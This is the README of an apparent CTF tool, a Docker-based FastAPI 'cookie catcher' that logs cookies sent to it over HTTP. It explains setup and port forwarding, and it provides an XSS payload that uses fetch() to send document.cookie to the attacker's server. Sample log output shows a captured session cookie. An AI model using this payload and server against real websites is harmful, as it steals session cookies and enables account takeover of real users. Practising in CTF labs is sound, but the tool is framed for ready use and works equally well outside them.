# CTF Cookie Catcher

A simple, lightweight, and containerized web server designed to catch and log cookies for Capture The Flag (CTF) challenges. Perfect for scenarios where you just need to spin up a server quickly to capture data from a target without too much hassle.


## Features

- **Dockerized for Simple Setup**: Get up and running with a single command, no need to install Python or dependencies on your host machine.
- **FastAPI Backend**: A fast and modern Python web framework.

## Setup

Make sure you have **Docker** and **Docker Compose** installed on your system.

Clone or download the project files to a directory on your machine. Open a terminal in the project directory and run the following command:

```bash
docker compose up
```

This command will build the Docker image and start the server. The program will be ready to catch cookies on port `8000`. You will see output for the server in your console unless you run it in detached mode with `-d`.

Make sure to forward port `8000` on your router to your server if your target is not on the same network.

## Usage

The program listens for incoming HTTP requests on port `8000` and logs the **request target** and **referer** header to both the console and a file named `cookies.log`.

Send a request like this to the server:
```
http://<YOUR-IP-ADDRESS>:8000/THE_DATA_I_WANT_TO_CAPTURE
```
Replace `<YOUR-IP-ADDRESS>` with the IP address of the machine where you are running the Docker container.

A very basic example XSS payload that sends the document cookie to your server:
```html
<script>fetch('http://<YOUR-IP-ADDRESS>:8000/' + document.cookie);</script>
```

Once the payload is triggered by the victim (the CTF bot), their cookie will be sent to your server. You can view the captured cookie in two ways:

1.  **Console Output**: The cookie and referer will be printed directly to the terminal where `docker-compose` is running.

    ```
    [09/20/2025 22:05:10] Cookie: session=aBcDeFgHiJkLmNoP, Referer: http://vulnerable-ctf-site.com/search
    ```

2.  **Log File**: A file named `cookies.log` will be created in the container at `/app/cookies.log` with the same information. This is useful for keeping a persistent record.
